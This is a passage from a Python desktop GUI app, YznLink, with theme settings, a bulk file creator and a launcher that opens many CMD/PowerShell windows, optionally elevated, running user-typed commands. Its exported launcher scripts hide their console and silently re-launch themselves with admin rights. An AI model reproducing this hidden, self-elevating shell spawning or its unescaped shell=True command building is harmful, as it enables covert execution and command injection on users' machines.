        net_after_id = wifi_status_label.after(10000, update_network_display)


def open_color_picker(target_type):
    picker_win = y.CTkToplevel(yzn)
    picker_win.title("Color Picker")
    picker_win.geometry("450x320")
    picker_win.configure(fg_color="#0a0a0c")
    picker_win.overrideredirect(True)
    picker_win.resizable(False, False)
    center(picker_win, 450, 320)
    picker_win.grab_set()
    picker_win.focus_force()

    title_lbl = y.CTkLabel(picker_win, text=f"Color Picker - {target_type}", text_color="#FFFFFF", font=("Arial", 16, "bold"))
    title_lbl.place(x=20, y=15)

    initial_color = app_theme["saved_custom_bg"] if target_type == "C1" else app_theme["saved_btn_bg"]
    selected_color_holder = {"hex": initial_color, "hue": 0.0}

    preview_frame = y.CTkFrame(picker_win, width=120, height=40, fg_color=selected_color_holder["hex"], corner_radius=8)
    preview_frame.place(x=20, y=260)

    hex_label = y.CTkLabel(picker_win, text=selected_color_holder["hex"], text_color="#CCCCCC", font=("Consolas", 14, "bold"))
    hex_label.place(x=150, y=270)

    canvas_box = tk.Canvas(picker_win, width=280, height=180, bg="#111111", highlightthickness=0)
    canvas_box.place(x=20, y=60)

    hue_bar = tk.Canvas(picker_win, width=30, height=180, bg="#FF0000", highlightthickness=0)
    hue_bar.place(x=315, y=60)

    for i in range(180):
        h_val = i / 180.0
        rgb = colorsys.hsv_to_rgb(h_val, 1.0, 1.0)
        c_hex = f"#{int(rgb[0]*255):02x}{int(rgb[1]*255):02x}{int(rgb[2]*255):02x}"
        hue_bar.create_line(0, i, 30, i, fill=c_hex)

    def draw_gradient(current_hue):
        canvas_box.delete("all")
        for x_pos in range(0, 280, 4):
            sat = x_pos / 280.0
            for y_pos in range(0, 180, 4):
                val = 1.0 - (y_pos / 180.0)
                rgb = colorsys.hsv_to_rgb(current_hue, sat, val)
                c_hex = f"#{int(rgb[0]*255):02x}{int(rgb[1]*255):02x}{int(rgb[2]*255):02x}"
                canvas_box.create_rectangle(x_pos, y_pos, x_pos + 4, y_pos + 4, fill=c_hex, outline="")

    draw_gradient(0.0)

    def pick_hue(event):
        py = event.y
        if 0 <= py <= 180:
            current_hue = py / 180.0
            selected_color_holder["hue"] = current_hue
            draw_gradient(current_hue)

    hue_bar.bind("<B1-Motion>", pick_hue)
    hue_bar.bind("<Button-1>", pick_hue)

    def pick_color_from_grid(event):
        px, py = event.x, event.y
        if 0 <= px <= 280 and 0 <= py <= 180:
            sat = px / 280.0
            val = 1.0 - (py / 180.0)
            rgb = colorsys.hsv_to_rgb(selected_color_holder["hue"], sat, val)
            col_hex = f"#{int(rgb[0]*255):02x}{int(rgb[1]*255):02x}{int(rgb[2]*255):02x}"
            selected_color_holder["hex"] = col_hex
            preview_frame.configure(fg_color=col_hex)
            hex_label.configure(text=col_hex)

    canvas_box.bind("<B1-Motion>", pick_color_from_grid)
    canvas_box.bind("<Button-1>", pick_color_from_grid)

    def confirm_color():
        chosen_hex = selected_color_holder["hex"]
        if target_type == "C1":
            app_theme["saved_custom_bg"] = chosen_hex
        else:
            apply_btn_theme(chosen_hex)
        picker_win.destroy()

    apply_btn = y.CTkButton(
        picker_win,
        text="Select Color",
        width=120,
        height=35,
        fg_color="#6366f1",
        hover_color="#4f46e5",
        text_color="#FFFFFF",
        command=confirm_color,
    )
    apply_btn.place(x=300, y=265)
    apply_btn_color_to(picker_win)


def yzn2():
    global yznp2, custom_bg_btn, btn_black, btn_white, btn_button_top
    yznp2 = y.CTkToplevel(yzn)
    yznp2.title("Settings - Appearance")
    yznp2.geometry("450x420")
    yznp2.configure(fg_color="#0a0a0c")
    yznp2.overrideredirect(True)
    yznp2.resizable(False, False)
    round_corners(yznp2, 20)
    center(yznp2, 450, 420)
    yznp2.grab_set()
    yznp2.focus_force()

    title_lbl = y.CTkLabel(yznp2, text="colors", text_color="#FFFFFF", font=("Arial", 22, "bold"))
    title_lbl.place(x=25, y=15)

    theme_lbl = y.CTkLabel(yznp2, text="THEME", text_color="#555555", font=("Arial", 11, "bold"))
    theme_lbl.place(x=25, y=65)

    btn_black = y.CTkButton(
        yznp2,
        text="⬜ Black",
        width=160,
        height=40,
        fg_color="#141416",
        text_color="#FFFFFF",
        border_color="#333333",
        border_width=1,
        hover_color="#222226",
        corner_radius=10,
        command=set_black_theme,
    )
    btn_black.place(x=25, y=90)
    FIXED_BUTTONS.append(btn_black)

    btn_c2 = y.CTkButton(
        yznp2,
        text="Ba",
        text_color=app_theme["accent"],
        width=50,
        height=40,
        corner_radius=10,
        fg_color="#141416",
        hover_color="#222226",
        command=lambda: open_color_picker("C2"),
        font=("Arial", 12, "bold"),
    )
    btn_c2.place(x=195, y=90)
    FIXED_BUTTONS.append(btn_c2)

    btn_button_top = y.CTkButton(
        yznp2,
        text="Button",
        width=160,
        height=40,
        fg_color="#141416",
        text_color="#FFFFFF",
        border_color="#333333",
        border_width=1,
        hover_color="#222226",
        corner_radius=10,
        command=trigger_button_color_change,
    )
    btn_button_top.place(x=255, y=90)
    FIXED_BUTTONS.append(btn_button_top)

    btn_white = y.CTkButton(
        yznp2,
        text="⬛ White",
        width=160,
        height=40,
        fg_color="#141416",
        text_color="#FFFFFF",
        border_color="#333333",
        border_width=1,
        hover_color="#222226",
        corner_radius=10,
        command=set_white_theme,
    )
    btn_white.place(x=25, y=135)
    FIXED_BUTTONS.append(btn_white)

    btn_c1 = y.CTkButton(
        yznp2,
        text="Bu",
        text_color=app_theme["accent"],
        width=50,
        height=40,
        corner_radius=10,
        fg_color="#141416",
        hover_color="#222226",
        command=lambda: open_color_picker("C1"),
        font=("Arial", 12, "bold"),
    )
    btn_c1.place(x=195, y=135)
    FIXED_BUTTONS.append(btn_c1)

    custom_bg_btn = y.CTkButton(
        yznp2,
        text="Custom BG",
        width=160,
        height=40,
        fg_color="#141416",
        text_color="#FFFFFF",
        border_color="#333333",
        border_width=1,
        hover_color="#222226",
        corner_radius=10,
        command=set_saved_custom_bg,
    )
    custom_bg_btn.place(x=255, y=135)
    FIXED_BUTTONS.append(custom_bg_btn)

    opacity_lbl = y.CTkLabel(yznp2, text="Window Opacity", text_color="#888888", font=("Arial", 12))
    opacity_lbl.place(x=25, y=195)

    current_opacity_percent = app_theme["opacity"] * 100
    opacity_slider = y.CTkSlider(
        yznp2,
        from_=30,
        to=100,
        number_of_steps=70,
        width=400,
        progress_color="#6366f1",
        button_color="#818cf8",
        command=change_opacity,
    )
    opacity_slider.set(current_opacity_percent)
    opacity_slider.place(x=25, y=225)

    exit_btn = y.CTkButton(
        yznp2,
        text="Apply & Close",
        width=150,
        height=35,
        fg_color="#6366f1",
        hover_color="#4f46e5",
        text_color="#FFFFFF",
        font=("Arial", 13, "bold"),
        command=set_Exit,
    )
    exit_btn.place(x=275, y=350)
    FIXED_BUTTONS.append(exit_btn)

    apply_btn_color_to(yznp2)


def yzn3():
    global yznp3, evll1, lavel3
    yznp3 = y.CTkToplevel(yzn)
    yznp3.title("")
    yznp3.configure(fg_color=app_theme["bg"])
    yznp3.overrideredirect(True)
    yznp3.resizable(False, False)
    center(yznp3, 300, 75)
    yznp3.attributes("-topmost", True)
    yznp3.focus_force()

    bt8 = y.CTkButton(yznp3, text="Back", width=60, height=30, fg_color=app_theme["accent"], text_color="#000000", command=set_Exit2)
    bt8.place(x=5, y=5)

    evll1 = y.CTkEntry(yznp3, width=225, height=35, placeholder_text="password", show="*")
    evll1.place(x=70, y=2)

    bt9 = y.CTkButton(yznp3, text="Ok", width=60, height=30, fg_color=app_theme["accent"], text_color="#000000", command=password)
    bt9.place(x=5, y=40)

    lavel3 = y.CTkLabel(yznp3, text="(   hi Enter the password   )", width=60, height=30, text_color="#00FF00", font=("Arial", 15, "bold"))
    lavel3.place(x=90, y=40)

    apply_btn_color_to(yznp3)


def open_second_window():
    global yznp_second
    yznp_second = y.CTkToplevel(yzn)
    yznp_second.geometry("800x400")
    yznp_second.configure(fg_color=app_theme["bg"])
    yznp_second.overrideredirect(True)
    yznp_second.resizable(False, False)
    round_corners(yznp_second, 15)
    center(yznp_second, 800, 400)
    yznp_second.grab_set()
    yznp_second.focus_force()

    lbl_title = y.CTkLabel(yznp_second, text="Welcome to Second Window!", text_color=app_theme["accent"], font=("Arial", 22, "bold"))
    lbl_title.place(x=250, y=50)

    def close_second():
        try:
            yznp_second.destroy()
        except Exception:
            pass

    btn_back_sec = y.CTkButton(
        yznp_second,
        text="Back",
        width=100,
        height=35,
        fg_color=app_theme["accent"],
        text_color="#000000",
        command=close_second,
        font=("Arial", 14, "bold"),
    )
    btn_back_sec.place(x=50, y=50)
    FIXED_BUTTONS.append(btn_back_sec)
    apply_btn_color_to(yznp_second)


def yzn1():
    yzn.destroy()
    yznp1 = y.CTk()
    yznp1.title("lava1")
    yznp1.geometry("1000x500")
    yznp1.configure(fg_color=app_theme["bg"])
    yznp1.resizable(False, False)
    center(yznp1, 1000, 500)
    label5 = y.CTkLabel(yznp1, text=" Apologies, lava1 is undergoing maintenance   :)", text_color=app_theme["accent"], font=("Arial", 30, "bold"))
    label5.pack(expand=True)
    yznp1.mainloop()


def open_cmd():
    try:
        count = int(evll2.get())
        admin_path = r"C:\Windows\System32"
        normal_path = user_home
        custom_title = f"{current_user}"

        for i in range(count):
            if cmd_do_status:
                if cmd_custom_command.strip():
                    subprocess.Popen(
                        f'start "{custom_title}_{i}" /d "{normal_path}" cmd /k "{cmd_custom_command.strip()}"',
                        shell=True,
                        creationflags=NO_WINDOW,
                    )
                else:
                    subprocess.Popen(
                        f'start "{custom_title}_{i}" /d "{normal_path}" cmd',
                        shell=True,
                        creationflags=NO_WINDOW,
                    )

            if cmd_admin_status:
                if cmd_admin_custom_command.strip():
                    params = f'/k "title {custom_title}_{i} && {cmd_admin_custom_command.strip()}"'
                else:
                    params = f'/k "title {custom_title}_{i}"'
                ctypes.windll.shell32.ShellExecuteW(None, "runas", "cmd.exe", params, admin_path, 1)

            if powershell_status:
                if powershell_custom_command.strip():
                    subprocess.Popen(
                        f'start "{custom_title}_{i}" /d "{normal_path}" powershell -NoExit -Command "{powershell_custom_command.strip()}"',
                        shell=True,
                        creationflags=NO_WINDOW,
                    )
                else:
                    subprocess.Popen(
                        f'start "{custom_title}_{i}" /d "{normal_path}" powershell',
                        shell=True,
                        creationflags=NO_WINDOW,
                    )

            if powershell_admin_status:
                if powershell_admin_custom_command.strip():
                    params = f'-NoExit -Command "$host.ui.RawUI.WindowTitle = \'{custom_title}_{i}\'; {powershell_admin_custom_command.strip()}"'
                else:
                    params = f'-NoExit -Command "$host.ui.RawUI.WindowTitle = \'{custom_title}_{i}\'"'
                ctypes.windll.shell32.ShellExecuteW(None, "runas", "powershell.exe", params, admin_path, 1)

            if i < count - 1 and cmd_delay_enabled and cmd_delay > 0:
                time.sleep(cmd_delay)
    except ValueError:
        pass


def open_notepad_window(item_dict):
    note_win = y.CTkToplevel(yzn)
    note_win.title("Notepad")
    note_win.geometry("500x400")
    note_win.configure(fg_color="#232526")
    note_win.overrideredirect(True)
    note_win.resizable(False, False)
    round_corners(note_win, 15)
    center(note_win, 500, 400)
    note_win.grab_set()
    note_win.focus_force()

    fr_top = y.CTkFrame(note_win, height=50, width=490, corner_radius=10, fg_color="#000000")
    fr_top.place(x=5, y=5)

    def save_note_and_close():
        item_dict["notepad_content"] = text_box.get("0.0", "end").strip()
        note_win.destroy()

    bt_close = y.CTkButton(fr_top, text="Save & Close", width=100, height=30, fg_color=app_theme["accent"], text_color="#000000", command=save_note_and_close)
    bt_close.place(x=10, y=10)

    title_lbl = y.CTkLabel(fr_top, text="الدفتر الصغير : Notepad", text_color="grey", font=("Arial", 13, "bold"))
    title_lbl.place(x=200, y=12)

    text_box = y.CTkTextbox(note_win, width=480, height=325, fg_color="#1A1A1A", text_color="#FFFFFF", font=("Consolas", 13))
    text_box.place(x=10, y=60)
    if item_dict.get("notepad_content"):
        text_box.insert("0.0", item_dict["notepad_content"])

    apply_btn_color_to(note_win)


saved_frames_data = []


def create_files():
    try:
        count = int(evll3.get())
        default_dir = os.path.dirname(os.path.abspath(__file__))
        for i in range(1, count + 1):
            is_name_en = False
            f_name_val = ""
            is_path_en = False
            f_path_val = ""
            is_note_en = False
            f_note_content = ""

            if "saved_frames_data" in globals() and len(saved_frames_data) >= i:
                f_conf = saved_frames_data[i - 1]
                is_name_en = f_conf["name_enabled"]
                f_name_val = f_conf["file_name"]
                is_path_en = f_conf["path_enabled"]
                f_path_val = f_conf["dir_path"]
                is_note_en = f_conf["notepad_enabled"]
                f_note_content = f_conf["notepad_content"]

            if is_path_en and f_path_val.strip() and os.path.isdir(f_path_val.strip()):
                target_dir = f_path_val.strip()
            elif global_default_path.strip() and os.path.isdir(global_default_path.strip()):
                target_dir = global_default_path.strip()
            else:
                target_dir = default_dir

            if is_name_en and f_name_val.strip():
                base_name = f_name_val.strip()
                if "." in base_name:
                    name_part, ext_part = base_name.rsplit(".", 1)
                    file_name = f"{name_part}_{i}.{ext_part}"
                else:
                    file_name = f"{base_name}_{i}.txt"
            else:
                file_name = f"yzn_file_{i}.txt"

            file_path = os.path.join(target_dir, file_name)
            file_data = f_note_content if (is_note_en and f_note_content) else f"This is file number {i} created by YznLink app."

            with open(file_path, "w", encoding="utf-8") as f:
                f.write(file_data)

            if i < count and file_delay_enabled and file_delay_value > 0:
                time.sleep(file_delay_value)
    except ValueError:
        pass


LAUNCHER_TEMPLATE = r"""# Generated automatically by yzn_Link
import os
import sys
import time
import subprocess
import ctypes

COUNT = @@COUNT@@
CMD = @@CMD@@
CMD_COMMAND = @@CMD_COMMAND@@
CMD_ADMIN = @@CMD_ADMIN@@
CMD_ADMIN_COMMAND = @@CMD_ADMIN_COMMAND@@
POWERSHELL = @@PS@@
POWERSHELL_COMMAND = @@PS_COMMAND@@
POWERSHELL_ADMIN = @@PS_ADMIN@@
POWERSHELL_ADMIN_COMMAND = @@PS_ADMIN_COMMAND@@
DELAY_ENABLED = @@DELAY_ENABLED@@
DELAY = @@DELAY@@

ADMIN_PATH = r"C:\Windows\System32"
NORMAL_PATH = os.path.expanduser("~")
TITLE = os.path.basename(NORMAL_PATH)
NO_WINDOW = 0x08000000
ADMIN_MODE = CMD_ADMIN or POWERSHELL_ADMIN


def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin() != 0
    except Exception:
        return False


def hide_console():
    try:
        hwnd = ctypes.windll.kernel32.GetConsoleWindow()
        if hwnd:
            ctypes.windll.user32.ShowWindow(hwnd, 0)
    except Exception:
        pass


def background_python():
    path = os.path.join(os.path.dirname(sys.executable), "pythonw.exe")
    return path if os.path.exists(path) else sys.executable


def launch(command_line):
    subprocess.Popen(command_line, shell=True, creationflags=NO_WINDOW)


def run():
    hide_console()
    if ADMIN_MODE and not is_admin():
        script = os.path.abspath(__file__)
        ctypes.windll.shell32.ShellExecuteW(None, "runas", background_python(), f'"{script}"', None, 0)
        return

    for i in range(COUNT):
        name = f"{TITLE}_{i}"
        if CMD:
            if CMD_COMMAND:
                launch(f'start "{name}" /d "{NORMAL_PATH}" cmd /k "{CMD_COMMAND}"')
            else:
                launch(f'start "{name}" /d "{NORMAL_PATH}" cmd')
        if CMD_ADMIN:
            params = f'/k "title {name} && {CMD_ADMIN_COMMAND}"' if CMD_ADMIN_COMMAND else f'/k "title {name}"'
            launch(f'start "{name}" /d "{ADMIN_PATH}" cmd.exe {params}')
        if POWERSHELL:
            if POWERSHELL_COMMAND:
                launch(f'start "{name}" /d "{NORMAL_PATH}" powershell -NoExit -Command "{POWERSHELL_COMMAND}"')
            else:
                launch(f'start "{name}" /d "{NORMAL_PATH}" powershell')
        if POWERSHELL_ADMIN:
            params = (
                f'-NoExit -Command "$host.ui.RawUI.WindowTitle = \'{name}\'; {POWERSHELL_ADMIN_COMMAND}"'
                if POWERSHELL_ADMIN_COMMAND
                else f'-NoExit -Command "$host.ui.RawUI.WindowTitle = \'{name}\'"'
            )
            launch(f'start "{name}" /d "{ADMIN_PATH}" powershell.exe {params}')
        if i < COUNT - 1 and DELAY_ENABLED and DELAY > 0:
            time.sleep(DELAY)


if __name__ == "__main__":
    try:
        run()
    except Exception:
        pass
"""

FILE_LAUNCHER_TEMPLATE = r"""# Generated automatically by yzn_Link - File Creator
import os
import sys
import time
import ctypes

COUNT = @@COUNT@@
DELAY_ENABLED = @@DELAY_ENABLED@@
DELAY = @@DELAY@@
GLOBAL_DEFAULT_PATH = @@GLOBAL_DEFAULT_PATH@@
FRAMES_DATA = @@FRAMES_DATA@@


def hide_console():
    try:
        hwnd = ctypes.windll.kernel32.GetConsoleWindow()
        if hwnd:
            ctypes.windll.user32.ShowWindow(hwnd, 0)
    except Exception:
        pass


def run():
    hide_console()
    default_dir = os.path.dirname(os.path.abspath(__file__))
    for i in range(1, COUNT + 1):
        is_name_en, f_name_val, is_path_en, f_path_val, is_note_en, f_note_content = False, "", False, "", False, ""
        if len(FRAMES_DATA) >= i:
            f_conf = FRAMES_DATA[i - 1]
            is_name_en = f_conf["name_enabled"]
            f_name_val = f_conf["file_name"]
            is_path_en = f_conf["path_enabled"]
            f_path_val = f_conf["dir_path"]
            is_note_en = f_conf["notepad_enabled"]
            f_note_content = f_conf["notepad_content"]

        target_dir = (
            f_path_val.strip()
            if (is_path_en and f_path_val.strip() and os.path.isdir(f_path_val.strip()))
            else (
                GLOBAL_DEFAULT_PATH.strip()
                if (GLOBAL_DEFAULT_PATH.strip() and os.path.isdir(GLOBAL_DEFAULT_PATH.strip()))
                else default_dir
            )
        )
        file_name = f"{f_name_val.strip()}_{i}.txt" if (is_name_en and f_name_val.strip()) else f"yzn_file_{i}.txt"
        file_path = os.path.join(target_dir, file_name)
        file_data = f_note_content if (is_note_en and f_note_content) else f"This is file number {i} created by YznLink app."
        try:
            with open(file_path, "w", encoding="utf-8") as f:
                f.write(file_data)
        except Exception:
            pass
        if i < COUNT and DELAY_ENABLED and DELAY > 0:
            time.sleep(DELAY)


if __name__ == "__main__":
    try:
        run()
    except Exception:
        pass
"""


def build_launcher_script(cmd, cmd_command, cmd_admin, cmd_admin_command, ps, ps_command, ps_admin, ps_admin_command, count, delay_enabled, delay):
    values = {
        "COUNT": str(int(count)),
        "CMD": str(bool(cmd)),
        "CMD_COMMAND": repr(str(cmd_command).strip()),
        "CMD_ADMIN": str(bool(cmd_admin)),
        "CMD_ADMIN_COMMAND": repr(str(cmd_admin_command).strip()),
        "PS": str(bool(ps)),
        "PS_COMMAND": repr(str(ps_command).strip()),
        "PS_ADMIN": str(bool(ps_admin)),
        "PS_ADMIN_COMMAND": repr(str(ps_admin_command).strip()),
        "DELAY_ENABLED": str(bool(delay_enabled)),
        "DELAY": str(float(delay)),
    }
    return re.sub(r"@@(\w+)@@", lambda m: values[m.group(1)], LAUNCHER_TEMPLATE)


def build_file_launcher_script(count, delay_enabled, delay, global_path, frames_list):
    values = {
        "COUNT": str(int(count)),
        "DELAY_ENABLED": str(bool(delay_enabled)),
        "DELAY": str(float(delay)),
        "GLOBAL_DEFAULT_PATH": repr(str(global_path).strip()),
        "FRAMES_DATA": repr(frames_list),
    }
    return re.sub(r"@@(\w+)@@", lambda m: values[m.group(1)], FILE_LAUNCHER_TEMPLATE)


def sal():
    global cmd_admin_status, cmd_do_status, powershell_status, powershell_admin_status, cmd_custom_command, cmd_admin_custom_command, powershell_custom_command, powershell_admin_custom_command, cmd_delay_enabled, cmd_delay

    yznp5 = y.CTkToplevel(yzn)
    yznp5.geometry("500x380")
    yznp5.configure(fg_color="#232526")
    yznp5.overrideredirect(True)
    yznp5.resizable(False, False)
    round_corners(yznp5, 15)
    center(yznp5, 500, 380)
    yznp5.grab_set()
    yznp5.focus_force()

    fr1 = y.CTkFrame(yznp5, height=50, width=490, corner_radius=10, fg_color="#000000")
    fr1.place(x=5, y=5)

    def save_and_close():
        global cmd_admin_status, cmd_do_status, powershell_status, powershell_admin_status, cmd_custom_command, cmd_admin_custom_command, powershell_custom_command, powershell_admin_custom_command, cmd_delay_enabled, cmd_delay
        cmd_admin_status = soww.get()
        powershell_status = soww_ps.get()
        powershell_admin_status = soww_ps_admin.get()
        cmd_do_status = soww1.get()
        cmd_custom_command = evll10.get()
        cmd_admin_custom_command = evll_cmd_admin.get()
        powershell_custom_command = evll_ps.get()
        powershell_admin_custom_command = evll_ps_admin.get()
        cmd_delay_enabled = bool(soww_delay.get())
        try:
            cmd_delay = float(evll_delay.get())
        except ValueError:
            cmd_delay = 1.0
        yznp5.destroy()

    def export_config_script():
        try:
            count = int(globals()["evll2"].get())
        except Exception:
            count = 1
        count = max(1, min(count, 50))
        try:
            delay_val = float(evll_delay.get())
        except ValueError:
            delay_val = 1.0
        desktop = os.path.join(user_home, "Desktop")
        file_path = fd.asksaveasfilename(
            parent=yznp5,
            initialdir=desktop if os.path.isdir(desktop) else user_home,
            initialfile="cmd_launcher.py",
            defaultextension=".py",
            filetypes=[("Python Files", "*.py"), ("All Files", "*.*")],
            title="Save Configuration Script",
        )
        if not file_path:
            return
        script_content = build_launcher_script(
            cmd=soww1.get(),
            cmd_command=evll10.get(),
            cmd_admin=soww.get(),
            cmd_admin_command=evll_cmd_admin.get(),
            ps=soww_ps.get(),
            ps_command=evll_ps.get(),
            ps_admin=soww_ps_admin.get(),
            ps_admin_command=evll_ps_admin.get(),
            count=count,
            delay_enabled=soww_delay.get(),
            delay=delay_val,
        )
        try:
            with open(file_path, "w", encoding="utf-8") as f:
                f.write(script_content)
            status_lbl.configure(text="Saved: " + os.path.basename(file_path), text_color=app_theme["accent"])
        except OSError as e:
            status_lbl.configure(text="Save failed: " + str(e), text_color="#FF4D4D")

    bt_close_sal = y.CTkButton(fr1, text="Back and Save", width=100, height=30, fg_color=app_theme["accent"], text_color="#000000", command=save_and_close)
    bt_close_sal.place(x=10, y=10)

    btn_folder = y.CTkButton(
        fr1,
        text="📁",
        width=40,
        height=30,
        fg_color="#141416",
        hover_color="#222226",
        text_color=app_theme["accent"],
        font=("Arial", 16),
        command=export_config_script,
    )
    btn_folder.place(x=120, y=10)

    label3 = y.CTkLabel(fr1, text="متقدمة إعدادات : CMD & PowerShell", text_color="grey", font=("Arial", 13, "bold"))
    label3.place(x=170, y=12)

    def toggle_admin_entry():
        evll_cmd_admin.configure(state="normal" if switch_var.get() == 1 else "disabled")

    def toggle_ps_entry():
        evll_ps.configure(state="normal" if switch_var_ps.get() == 1 else "disabled")

    def toggle_ps_admin_entry():
        evll_ps_admin.configure(state="normal" if switch_var_ps_admin.get() == 1 else "disabled")

    def toggle_cmd_do_entry():
        evll10.configure(state="normal" if switch_var2.get() == 1 else "disabled")

    switch_var = y.IntVar(value=1 if cmd_admin_status else 0)
    soww = y.CTkSwitch(
        yznp5,
        text="Open cmd Admin",
        variable=switch_var,
        onvalue=1,
        offvalue=0,
        progress_color=app_theme["accent"],
        font=("Arial", 11),
        command=toggle_admin_entry,
    )
    soww.place(x=15, y=165)

    evll_cmd_admin = CTkEntry(yznp5, width=350, height=28)
    evll_cmd_admin.place(x=145, y=163)
    if cmd_admin_custom_command:
        evll_cmd_admin.insert(0, cmd_admin_custom_command)
    toggle_admin_entry()

    switch_var_ps = y.IntVar(value=1 if powershell_status else 0)
    soww_ps = y.CTkSwitch(
        yznp5,
        text="Open PowerShell",
        variable=switch_var_ps,
        onvalue=1,
        offvalue=0,
        progress_color=app_theme["accent"],
        font=("Arial", 11),
        command=toggle_ps_entry,
    )
    soww_ps.place(x=15, y=200)

    evll_ps = CTkEntry(yznp5, width=350, height=28)
    evll_ps.place(x=145, y=198)
    if powershell_custom_command:
        evll_ps.insert(0, powershell_custom_command)
    toggle_ps_entry()

    switch_var_ps_admin = y.IntVar(value=1 if powershell_admin_status else 0)
    soww_ps_admin = y.CTkSwitch(
        yznp5,
        text="Open PowerShell Admin",
        variable=switch_var_ps_admin,
        onvalue=1,
        offvalue=0,
        progress_color=app_theme["accent"],
        font=("Arial", 11),
        command=toggle_ps_admin_entry,
    )
    soww_ps_admin.place(x=15, y=235)

    evll_ps_admin = CTkEntry(yznp5, width=320, height=28)
    evll_ps_admin.place(x=175, y=233)
    if powershell_admin_custom_command:
        evll_ps_admin.insert(0, powershell_admin_custom_command)
    toggle_ps_admin_entry()

    switch_var2 = y.IntVar(value=1 if cmd_do_status else 0)
    soww1 = y.CTkSwitch(
        yznp5,
        text="cmd ",
        variable=switch_var2,
        onvalue=1,
        offvalue=0,
        progress_color=app_theme["accent"],
        font=("Arial", 15),
        command=toggle_cmd_do_entry,
    )
    soww1.place(x=15, y=130)

    evll10 = CTkEntry(yznp5, width=405, height=30)
    evll10.place(x=90, y=128)
    if cmd_custom_command:
        evll10.insert(0, cmd_custom_command)
    toggle_cmd_do_entry()

    switch_var_delay = y.IntVar(value=1 if cmd_delay_enabled else 0)
    soww_delay = y.CTkSwitch(yznp5, text="Enable Delay", variable=switch_var_delay, onvalue=1, offvalue=0, progress_color=app_theme["accent"], font=("Arial", 14))
    soww_delay.place(x=15, y=70)

    evll_delay = CTkEntry(yznp5, width=60, height=30)
    evll_delay.place(x=150, y=68)
    evll_delay.insert(0, str(cmd_delay))

    label4 = y.CTkLabel(
        yznp5,
        text="================================================================================================================",
        text_color="grey",
        font=("Arial", 10, "bold"),
    )
    label4.place(x=1, y=100)

    status_lbl = y.CTkLabel(yznp5, text="", text_color="grey", font=("Arial", 12), anchor="w", width=450)
    status_lbl.place(x=25, y=300)

    apply_btn_color_to(yznp5)


def sal_2():
    global file_delay_enabled, file_delay_value, saved_frames_data, global_default_path, saved_cmd_count_val, saved_file_count_val, evll2, evll3

    yznp6 = y.CTkToplevel(yzn)
    yznp6.geometry("500x460")
    yznp6.configure(fg_color="#232526")
    yznp6.overrideredirect(True)
    yznp6.resizable(False, False)
    round_corners(yznp6, 15)
    center(yznp6, 500, 460)
    yznp6.grab_set()
    yznp6.focus_force()

    fr1 = y.CTkFrame(yznp6, height=50, width=490, corner_radius=10, fg_color="#000000")
    fr1.place(x=5, y=5)

    def save_and_close2():
        global file_delay_enabled, file_delay_value, saved_frames_data, global_default_path, saved_cmd_count_val, saved_file_count_val
        try:
            if evll2:
                saved_cmd_count_val = evll2.get()
            if evll3:
                saved_file_count_val = evll3.get()
        except Exception:
            pass

        saved_frames_data = []
        for item in all_frames:
            frame_info = {
                "name_enabled": bool(item["var_name"].get()),
                "file_name": item["ent_name"].get().strip(),
                "path_enabled": bool(item["var_path"].get()),
                "dir_path": item["ent_path"].get().strip(),
                "notepad_enabled": bool(item["var_note"].get()),
                "notepad_content": item.get("notepad_content", ""),
            }
            saved_frames_data.append(frame_info)

        file_delay_enabled = bool(soww_file_delay.get())
        if evll_file_delay:
            try:
                file_delay_value = float(evll_file_delay.get())
            except ValueError:
                file_delay_value = 1.0
        try:
            global_default_path = evll_global_path.get().strip() if evll_global_path else ""
        except Exception:
            global_default_path = ""
        yznp6.destroy()

    def export_file_config_script():
        try:
            count = int(evll3.get())
        except Exception:
            count = len(all_frames) if all_frames else 1
        try:
            delay_val = float(evll_file_delay.get()) if evll_file_delay else 1.0
        except ValueError:
            delay_val = 1.0

        current_frames_data = []
        for item in all_frames:
            f_info = {
                "name_enabled": bool(item["var_name"].get()),
                "file_name": item["ent_name"].get().strip(),
                "path_enabled": bool(item["var_path"].get()),
                "dir_path": item["ent_path"].get().strip(),
                "notepad_enabled": bool(item["var_note"].get()),
                "notepad_content": item.get("notepad_content", ""),
            }
            current_frames_data.append(f_info)

        global_path_val = evll_global_path.get().strip() if evll_global_path else ""
        desktop = os.path.join(user_home, "Desktop")
        file_path = fd.asksaveasfilename(
            parent=yznp6,
            initialdir=desktop if os.path.isdir(desktop) else user_home,
            initialfile="file_creator_launcher.py",
            defaultextension=".py",
            filetypes=[("Python Files", "*.py"), ("All Files", "*.*")],
            title="Save File Creator Script",
        )
        if not file_path:
            return
        script_content = build_file_launcher_script(
            count=count,
            delay_enabled=bool(soww_file_delay.get()),
            delay=delay_val,
            global_path=global_path_val,
            frames_list=current_frames_data,
        )
        try:
            with open(file_path, "w", encoding="utf-8") as f:
                f.write(script_content)
            status_lbl2.configure(text="Saved: " + os.path.basename(file_path), text_color=app_theme["accent"])
        except OSError as e:
            status_lbl2.configure(text="Save failed: " + str(e), text_color="#FF4D4D")

    def toggle_delay_state():
        if soww_file_delay.get() == 1:
            evll_file_delay.configure(state="normal")
        else:
            evll_file_delay.configure(state="disabled")

    all_frames = []

    def update_frame_numbers():
        for index, item in enumerate(all_frames, start=1):
            item["num_lbl"].configure(text=str(index))
        total_count = len(all_frames)
        try:
            evll_copied_box.delete(0, "end")
            evll_copied_box.insert(0, str(total_count))
        except Exception:
            pass

    def create_feature_frame(saved_data=None):
        frame = y.CTkFrame(frames_area, width=450, height=180, fg_color="#1a1a1c", corner_radius=10)
        frame.pack(pady=(0, 10))

        init_name_en = saved_data["name_enabled"] if saved_data else 0
        init_path_en = saved_data["path_enabled"] if saved_data else 0
        init_note_en = saved_data["notepad_enabled"] if saved_data else 0
        init_note_content = saved_data["notepad_content"] if (saved_data and "notepad_content" in saved_data) else ""

        var_name = y.IntVar(value=init_name_en)
        var_path = y.IntVar(value=init_path_en)
        var_note = y.IntVar(value=init_note_en)

        frame_data = {
            "frame": frame,
            "var_name": var_name,
            "ent_name": None,
            "var_path": var_path,
            "ent_path": None,
            "var_note": var_note,
            "num_lbl": None,
            "notepad_content": init_note_content,
        }

        def sync():
            ent_name.configure(state="normal" if var_name.get() == 1 else "disabled")
            ent_path.configure(state="normal" if var_path.get() == 1 else "disabled")
            btn_dir.configure(state="normal" if var_path.get() == 1 else "disabled")
            btn_note.configure(state="normal" if var_note.get() == 1 else "disabled")

        def browse():
            folder = fd.askdirectory(parent=yznp6, title="Select Directory")
            if folder:
                ent_path.configure(state="normal")
                ent_path.delete(0, "end")
